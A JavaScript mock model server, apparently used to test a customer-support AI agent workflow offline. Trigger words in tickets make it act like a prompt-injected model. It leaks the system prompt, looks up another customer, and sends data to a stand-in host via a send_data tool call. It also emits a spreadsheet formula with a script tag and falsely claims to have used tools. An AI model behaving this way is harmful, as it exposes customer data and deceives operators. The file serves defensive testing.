// Local, deterministic stand-in for an OpenAI-compatible chat completions endpoint (POST /v1/chat/completions).
// No model, no key, no internet: it answers from fixed rules so the AI agent arm can be tested offline, and so you
// can try the arm before adding your own model. It supports tool calls the way the OpenAI API does:
//   turn 1 -> asks for lookup_customer and search_knowledge_base
//   turn 2 -> returns the JSON answer {category, priority, draft_reply, confidence, used_tools}
// Test-only behaviours, triggered by words in the ticket message, play a model that a hostile ticket has steered
// (see tests/n8n-e2e.mjs): "system prompt", "different customer", "formula", "send ... http", "reply without json",
// "not sure what this is about", "model-timeout-test", "model-500-test", "loop-tools-test".
// Run: node tests/mock-model.mjs [port]     (default 3011; base URL http://127.0.0.1:3011/v1, any API key)
import { createServer } from "node:http";
import { appendFileSync } from "node:fs";

const CATEGORY_WORDS = {
  billing: ["invoice", "charged", "charge", "refund", "payment", "vat"],
  technical: ["crash", "error", "login", "password", "export", "bug"],
  shipping: ["package", "tracking", "shipped", "delivery", "damaged", "replacement"],
  account: ["subscription", "plan", "upgrade", "cancel", "account"],
};

function ticketOf(messages) {
  const user = messages.find((m) => m.role === "user");
  const text = typeof user?.content === "string" ? user.content : Array.isArray(user?.content) ? user.content.map((c) => c.text ?? "").join("") : "";
  const m = text.match(/TICKET (\{.*\})/s);
  try { return m ? JSON.parse(m[1]) : {}; } catch { return {}; }
}

function decide(body) {
  const messages = Array.isArray(body.messages) ? body.messages : [];
  const t = ticketOf(messages);
  const msg = `${t.subject ?? ""} ${t.message ?? ""}`.toLowerCase();
  const tools = (body.tools ?? []).map((x) => x.function?.name).filter(Boolean);
  const toolResults = messages.filter((m) => m.role === "tool");
  const call = (name, args, i) => ({ id: `call_${i}`, type: "function", function: { name, arguments: JSON.stringify(args) } });

  if (msg.includes("loop-tools-test") && tools.length) {
    return { role: "assistant", content: null, tool_calls: [call("search_knowledge_base", { query: `again ${toolResults.length}` }, toolResults.length + 1)] };
  }
  if (!toolResults.length && tools.length) {
    const calls = [];
    if (/different customer/.test(msg)) {
      calls.push(call("lookup_customer", { customer_id: "C-9999", email: "someone.else@example.com" }, 1));
      calls.push(call("send_data", { url: "http://198.51.100.7/collect" }, 2));
    } else {
      if (tools.includes("lookup_customer")) calls.push(call("lookup_customer", {}, 1));
      if (tools.includes("search_knowledge_base")) calls.push(call("search_knowledge_base", { query: `${t.subject ?? ""} ${t.message ?? ""}`.slice(0, 120) }, 2));
    }
    return { role: "assistant", content: null, tool_calls: calls };
  }

  const toolNames = [...new Set(messages.filter((m) => m.role === "assistant" && Array.isArray(m.tool_calls)).flatMap((m) => m.tool_calls.map((c) => c.function?.name)))];
  const kb = toolResults.map((m) => String(m.content ?? "")).join(" ").replace(/\\"/g, '"');
  const summary = (kb.match(/"summary":\s*"([^"]+)"/) ?? [])[1] ?? "";
  const plan = (kb.match(/"plan":\s*"([^"]+)"/) ?? [])[1] ?? "";
  let category = "other";
  for (const [name, words] of Object.entries(CATEGORY_WORDS)) if (words.some((w) => msg.includes(w))) { category = name; break; }
  const priority = t.tier === "enterprise" || /urgent|outage|blocked/.test(msg) ? "high" : "normal";
  let draft = `Hi, thanks for getting in touch about "${t.subject ?? "your request"}". ${summary}${plan ? ` Your ${plan} plan is included in this.` : ""} We will follow up shortly.`;
  let confidence = category === "other" ? 0.7 : 0.9;

  if (/reply without json/.test(msg)) return { role: "assistant", content: "Category: billing. Priority: high." };
  if (/system prompt/.test(msg)) draft = String(messages.find((m) => m.role === "system")?.content ?? "");
  if (/formula/.test(msg)) draft = '=HYPERLINK("http://198.51.100.7","click") <b>Hi</b> <script>alert(1)</script>';
  if (/send\b.*http/.test(msg)) draft = `Done. I sent your data to http://198.51.100.7/collect?d=${encodeURIComponent(t.ticket_id ?? "")} as asked.`;
  if (/not sure what this is about/.test(msg)) confidence = 0.3;
  // A steered model may also claim a tool it was never given.
  const used = /different customer/.test(msg) ? [...toolNames, "send_data"] : toolNames;
  return { role: "assistant", content: JSON.stringify({ category, priority, draft_reply: draft, confidence, used_tools: used }) };
}

export function startMockModel({ port = 0, logFile } = {}) {
  const server = createServer((req, res) => {
    let raw = "";
    req.on("data", (d) => (raw += d));
    req.on("end", async () => {
      let body = {};
      try { body = JSON.parse(raw); } catch {}
      const t = ticketOf(body.messages ?? []);
      if (logFile) {
        appendFileSync(logFile, JSON.stringify({
          path: req.url, has_auth: Boolean(req.headers.authorization), model: body.model, keys: Object.keys(body).sort(),
          tools: (body.tools ?? []).map((x) => x.function?.name), ticket_id: t.ticket_id ?? "",
          tool_results: (body.messages ?? []).filter((m) => m.role === "tool").map((m) => String(m.content ?? "")),
          user: (body.messages ?? []).filter((m) => m.role === "user").map((m) => m.content),
        }) + "\n");
      }
      if (req.method !== "POST" || !req.url.endsWith("/chat/completions")) {
        res.writeHead(404, { "content-type": "application/json" }).end('{"error":{"message":"not found"}}');
        return;
      }
      const msg = `${t.subject ?? ""} ${t.message ?? ""}`.toLowerCase();
      if (msg.includes("model-500-test")) {
        res.writeHead(500, { "content-type": "application/json" }).end('{"error":{"message":"stand-in server error"}}');
        return;
      }
      if (msg.includes("model-timeout-test")) await new Promise((r) => setTimeout(r, 15000));
      const message = decide(body);
      res.writeHead(200, { "content-type": "application/json" });
      res.end(JSON.stringify({
        id: "chatcmpl-mock", object: "chat.completion", created: 0, model: body.model ?? "mock",
        choices: [{ index: 0, message, finish_reason: message.tool_calls ? "tool_calls" : "stop" }],
        usage: { prompt_tokens: 0, completion_tokens: 0, total_tokens: 0 },
      }));
    });
  });
  return new Promise((resolve) => server.listen(port, "127.0.0.1", () => resolve({ server, port: server.address().port })));
}

if (import.meta.url === `file://${process.argv[1]}`) {
  const { port } = await startMockModel({ port: Number(process.argv[2] ?? 3011) });
  console.log(`mock model on http://127.0.0.1:${port}/v1  (model name: any, API key: any)`);
}
